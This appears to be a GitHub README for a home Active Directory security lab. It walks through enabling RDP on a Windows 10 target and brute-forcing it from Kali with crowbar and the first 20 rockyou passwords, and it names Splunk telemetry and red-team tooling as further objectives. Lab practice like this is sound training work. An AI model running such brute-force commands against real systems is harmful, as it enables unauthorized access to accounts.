### After installing Windows Server and installing AD domain service on it and creating 2 ou's and 2 users and joining Windows 10 to the domain  
View this PDF file https://github.com/noor-nas24/AD-basic/blob/3e426b31a23d1e4c90d5f21dfd1bd672fbf23e2c/AD..pdf 

# Objective 
1. Brute-force attack with Kali
2. View telemetry with Splunk
3. Set up and install ART [Automatic red team]


# On Windows10 [target] enable remote desktop
1. Go to advanced settings & log in with administrator credentials
2. Remote tab -->allow mode ....-->select users-->add the 2 users who created befor

# On Kali, configure the network and ensure updates 

```
sudo apt-get update && sudo  apt-get upgrade -y
```

Creat new directory 
```
mkdir ad-project 
```
Install crowbar [Brute-force tool]

```
sudo apt-get install -y crowbar
```
I will use the rockyou file that is in Kali 

```
 cp rockyou.txt ~/Desktop/ad-project/
```
Will use the first 20 passwords

```
 head -n 20 rockyou.txt > password 

 crowbar -b rdp - u [user]  -C password.txt -s [ip target/32]  -n 1

```

<img width="917" height="102" alt="image" src="https://github.com/user-attachments/assets/b3596ce2-6d95-4182-a9a1-b025bb6faaff" />


